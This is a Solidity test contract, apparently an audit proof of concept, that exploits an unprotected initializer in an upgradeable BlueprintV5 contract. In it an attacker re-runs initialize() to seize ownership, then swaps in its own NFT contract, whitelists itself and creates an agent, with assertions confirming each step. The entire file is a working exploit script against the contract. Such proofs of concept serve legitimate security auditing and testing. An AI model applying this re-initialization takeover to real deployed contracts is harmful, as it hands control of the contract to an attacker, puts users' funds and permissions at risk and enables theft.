// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../src/BlueprintV5.sol";

contract Exploit_199_L08_r2 is ExhibitHarness {
    address internal attacker;
    MockERC721 internal nft;

    function exploit() internal override {
        _impact("token_decimals", 18);
        attacker = address(0xA77AC4);
        _attacker(attacker);
        _victim(address(0xBEEF));
        _protocol(address(blueprint));

        // Attacker attempts to re-initialize the upgradeable contract.
        vm.prank(attacker);
        bool ok = _bypass("attackerReinitialize", address(blueprint), abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok, "reinitialize did not succeed");

        // If reinit succeeded, attacker is now owner and can whitelist self + mint agent.
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");

        nft = new MockERC721();
        vm.startPrank(attacker);
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 0);
        bytes32 pid = keccak256("attacker-project");
        blueprint.createAgentWithWhitelistUsers(pid, "proposal", address(0), "server", 0);
        vm.stopPrank();

        assertTrue(blueprint.isWhitelistUser(attacker), "attacker not whitelisted");
    }
}

